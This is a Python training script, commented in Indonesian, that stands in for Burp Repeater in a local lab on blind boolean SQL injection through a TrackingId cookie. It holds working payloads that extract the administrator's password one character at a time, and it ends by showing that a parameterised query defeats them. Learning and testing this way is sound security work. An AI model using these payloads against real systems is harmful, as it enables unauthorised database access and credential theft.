#!/usr/bin/env python3
"""
repeater_blind.py — PENGGANTI Burp Repeater untuk blind SQLi conditional
responses (BUKAN Burp Suite). Lesson 7 Ronde 3 (Bounty-Security Hari-1).

Alur Burp yang ditiru:
  1. Request ditemukan di Proxy > HTTP history (GET /blind-bool dengan
     cookie TrackingId) -> "Send to Repeater".
  2. Repeater: kirim baseline apa adanya, lalu ubah SATU hal (nilai
     cookie TrackingId), kirim lagi, bandingkan respons.
  3. Oracle: ada/tidaknya teks "Welcome back" di body (status selalu 200,
     tidak ada data query, tidak ada error) — persis lab PortSwigger
     "Blind SQL injection with conditional responses".

Target: HANYA http://127.0.0.1:8767/blind-bool (lab-03/app_r3.py, mode
cookie TrackingId — tabel tracking seed 'abc123' -> wiener; password
administrator dummy 's3cure-admin-99'). TIDAK ADA request ke host lain.
TANPA Intruder: semua payload diketik manual, satu per satu, seperti
mengedit request di tab Repeater Burp dan menekan Send.

Payload (nilai cookie TrackingId; 'abc123' = nilai asli yang dikenali):
  baseline      abc123
  #1 (BENAR)   abc123' AND '1'='1'--
  #2 (SALAH)   abc123' AND '1'='2'--
  #3 (pos1=s?) abc123' AND (SELECT substr(password,1,1) FROM users
                WHERE username='administrator')='s'--
  #4 (pos1=a?) ... ='a'--
  #5 (pos2=3?) ... substr(password,2,1)='3'--
  #6 (pos2=a?) ... substr(password,2,1)='a'--
  #7 (pos3=c?) ... substr(password,3,1)='c'--
  #8 (pos3=a?) ... substr(password,3,1)='a'--
  # `--` di akhir WAJIB: template query aplikasi menambahkan kutip
  # penutup (tracking_id = '<nilai>'), dan kondisi yang berakhir dengan
  # literal lengkap (mis. ='s') akan menghasilkan kutip ganda ('s'')
  # -> error SQL -> ditelan -> 0 baris -> "Welcome back" hilang, persis
  # seperti kondisi SALAH (false negative yang senyap!). Tanpa `--`,
  # payload benar pun terlihat salah. Pelajaran ronde 3: bila oracle
  # selalu FALSE, curigai dulu sintaks payload sebelum menyimpulkan
  # tidak ada celah (lihat lesson-07-burp-ronde-3.md §5).
  (+ pembanding aman: #1 yang BENAR ke /blind-bool-aman -> harus hilang)

Cara pakai (app_r3.py harus jalan di 8767):
  python3 repeater_blind.py [--tee repeater-blind-output.txt]
"""
import argparse
import sys
import urllib.request
import urllib.error

BASE = "http://127.0.0.1:8767"

_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def send(tracking):
    """GET /blind-bool dengan cookie TrackingId=<tracking>.
    Kembalikan (status, body, panjang)."""
    req = urllib.request.Request(
        BASE + "/blind-bool", headers={"Cookie": f"TrackingId={tracking}"})
    try:
        with _OPENER.open(req, timeout=10) as r:
            body = r.read().decode("utf-8", "replace")
            return r.status, body, len(body)
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", "replace")
        return e.code, body, len(body)


def send_aman(tracking):
    req = urllib.request.Request(
        BASE + "/blind-bool-aman",
        headers={"Cookie": f"TrackingId={tracking}"})
    try:
        with _OPENER.open(req, timeout=10) as r:
            body = r.read().decode("utf-8", "replace")
            return r.status, body, len(body)
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", "replace")
        return e.code, body, len(body)


def cond(pos, ch):
    # `-- ` di akhir: komentari kutip penutup template (lihat header).
    return (f"abc123' AND (SELECT substr(password,{pos},1) FROM users "
            f"WHERE username='administrator')='{ch}'-- ")


CASES = [
    ("BASELINE", "abc123",
     "nilai TrackingId asli (dikenali aplikasi)"),
    ("#1 kontrol BENAR", "abc123' AND '1'='1'-- ",
     "kondisi yang pasti benar -> 'Welcome back' HARUS muncul"),
    ("#2 kontrol SALAH", "abc123' AND '1'='2'-- ",
     "kondisi yang pasti salah -> 'Welcome back' HARUS hilang"),
    ("#3 pos1 = 's' ?", cond(1, "s"),
     "tebakan karakter ke-1 password admin = 's'"),
    ("#4 pos1 = 'a' ?", cond(1, "a"),
     "tebakan SALAH karakter ke-1 (kontrol negatif per posisi)"),
    ("#5 pos2 = '3' ?", cond(2, "3"),
     "tebakan karakter ke-2 password admin = '3'"),
    ("#6 pos2 = 'a' ?", cond(2, "a"),
     "tebakan SALAH karakter ke-2 (kontrol negatif per posisi)"),
    ("#7 pos3 = 'c' ?", cond(3, "c"),
     "tebakan karakter ke-3 password admin = 'c'"),
    ("#8 pos3 = 'a' ?", cond(3, "a"),
     "tebakan SALAH karakter ke-3 (kontrol negatif per posisi)"),
]


def main():
    ap = argparse.ArgumentParser(description="Pengganti Burp Repeater — blind boolean (lab lokal saja)")
    ap.add_argument("--tee", help="tulis output juga ke file ini")
    args = ap.parse_args()
    out = open(args.tee, "w") if args.tee else None

    def emit(s=""):
        print(s)
        if out:
            out.write(s + "\n")

    emit("=" * 72)
    emit("REPEATER (pengganti Burp) — Blind SQLi conditional responses")
    emit("Target HANYA http://127.0.0.1:8767/blind-bool (lab-03/app_r3.py)")
    emit("Oracle: ada/tidaknya teks 'Welcome back' (status selalu 200).")
    emit("Semua payload MANUAL — tanpa Intruder, tanpa sqlmap.")
    emit("=" * 72)
    results = []
    for label, tracking, note in CASES:
        status, body, length = send(tracking)
        welcome = "Welcome back" in body
        results.append((label, tracking, status, length, welcome))
        emit(f"\n--- {label} ---")
        emit(f"GET /blind-bool   [Cookie: TrackingId={tracking}]")
        emit(f"-> {status} | panjang respons: {length} karakter | "
             f"'Welcome back': {'MUNCUL' if welcome else 'HILANG'}")
        emit(f"   ({note})")

    emit("\n" + "-" * 72)
    emit("TABEL PERBANDINGAN (9 percobaan: baseline + 2 kontrol + 6 tebakan)")
    emit(f"{'Percobaan':<18} {'Status':<7} {'Panjang (kar.)':<8} 'Welcome back'")
    for label, _, status, length, welcome in results:
        emit(f"{label:<18} {status:<7} {length:<8} {'MUNCUL' if welcome else 'HILANG'}")

    # Kesimpulan dari oracle: kontrol dulu, baru ekstraksi.
    _, _, _, _, w_base = results[0]
    _, _, _, _, w_true = results[1]
    _, _, _, _, w_false = results[2]
    assert w_base and w_true and not w_false, "oracle kontrol gagal!"
    extracted = ""
    for pos, (t_idx, f_idx) in ((1, (3, 4)), (2, (5, 6)), (3, (7, 8))):
        w_t = results[t_idx][4]
        w_f = results[f_idx][4]
        assert w_t and not w_f, f"pasangan posisi {pos} tidak konsisten!"
        ch = {"1": "s", "2": "3", "3": "c"}[str(pos)]
        extracted += ch
    emit("\nKESIMPULAN:")
    emit("  Oracle TERBUKTI: baseline MUNCUL, 1=1 MUNCUL, 1=2 HILANG.")
    emit(f"  3 karakter pertama password administrator: '{extracted}'")
    emit("  (s3c — cocok dengan s3cure-admin-99 yang terbukti lewat UNION")
    emit("   di Lesson 3 Ronde 1 dan blind boolean q-mode di Ronde 3.)")

    # Pembanding aman: payload kontrol BENAR ke endpoint berparameter.
    status, body, length = send_aman("abc123' AND '1'='1'-- ")
    welcome = "Welcome back" in body
    emit("\n--- PEMBANDING AMAN: /blind-bool-aman, payload #1 (1=1) ---")
    emit(f"GET /blind-bool-aman   [Cookie: TrackingId=abc123' AND '1'='1'-- ]")
    emit(f"-> {status} | panjang respons: {length} karakter | "
         f"'Welcome back': {'MUNCUL' if welcome else 'HILANG'}")
    assert not welcome, "pembanding aman gagal: payload masih dieksekusi!"
    emit("=> PERBAIKAN TERBUKTI: query berparameter membuat payload kondisional")
    emit("   menjadi string biasa — tidak ada oracle, tidak ada ekstraksi.")
    emit("=" * 72)
    if out:
        out.close()


if __name__ == "__main__":
    main()
